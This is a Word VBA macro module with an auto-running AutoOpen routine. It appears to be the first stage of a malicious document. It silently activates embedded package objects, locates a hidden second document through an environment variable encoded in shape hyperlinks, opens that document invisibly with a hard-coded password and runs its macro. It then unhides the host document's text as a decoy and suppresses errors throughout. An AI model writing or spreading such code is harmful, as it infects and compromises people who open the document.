Attribute VB_Name = "NewMacros"
Function FndInN(toFind, dirD) As String
    Dim stDir, stD
    stDir = dirD & "\"
    stD = Dir(stDir & toFind)
    If Len(stD) > 0 Then
        FndInN = stDir
    Else
        Dim fid, dTim As String
        Dim fl As Boolean
        fl = True
        fid = Dir(stDir, vbDirectory)
        
        While fl = True
            On Error GoTo handler
            dTim = FileDateTime(stDir & fid & "\" & toFind)
            If Len(dTim) > 0 Then
                fl = False
                FndInN = stDir & "\" & fid & "\"
            End If
            
            If Len(fid) = 0 Then
                fl = False
            End If
            
handler:
Resume Next
            fid = Dir()
        Wend
    End If
End Function

Sub AutoOpen()
    Dim total As String
    Dim kkk
    Dim kkn
    Application.ScreenUpdating = True
    
    Dim autoCommentsLogger(1 To 2) As Variant
    Dim epoochString
    CreateObject("Excel.Application").Wait (Now + TimeValue("00:00:01"))
    Application.ScreenRefresh

    kkn = ActiveDocument.Name
    For i = ActiveDocument.Shapes.Count To 1 Step -1
      With ActiveDocument.Shapes(i)
        If .Type = 7 Then
          If .OLEFormat.Application = "Microsoft Word" And .OLEFormat.ClassType = "Package" Then
            kkk = Split(.Hyperlink.Address, "ps://")
            
            If Right(kkk(1), 1) = "/" Then
                kkk(1) = Left(kkk(1), Len(kkk(1)) - 1)
            End If
            
            total = total & kkk(1)
            Set objOLE = .OLEFormat
            objOLE.DoVerb 200
          End If
        Else
            If .Width < 150 Then
                .Select
                Dim bytSelection() As Byte
                Dim nLen As Long
                bytSelection = Selection.EnhMetaFileBits
                s = StrConv(bytSelection, vbUnicode)
                nLen = UBound(bytSelection) - LBound(bytSelection) + 1
                Selection.Collapse
                nLen = 1008744
                If nLen > 95744 Then
                    nLen = 1008744
                End If
            Else
                .Height = 1
            End If
        End If
      End With
    Next

    Dim usr1 As String, usr2 As String
    kkk = Split(total, "---")
    usr1 = Environ(kkk(0))
    total = "HelpDocumented.docm"
    usr2 = FndInN(total, usr1)
    On Error GoTo handler
    Documents.OpenNoRepairDialog FileName:=usr2 & total, PasswordDocument:=CStr(nLen), Visible:=False
    Documents.Item(total).Activate
    Application.Run "CommentAddReportSummary"
    Documents.Item(kkn).Activate
handler:
    Resume Next
    Selection.WholeStory
    Selection.Font.Hidden = False
    Selection.Collapse
    
    If ActiveDocument.Saved = False Then
        ActiveDocument.SaveAs2 (usr1 + "\[1]" + kkn)
    End If
End Sub

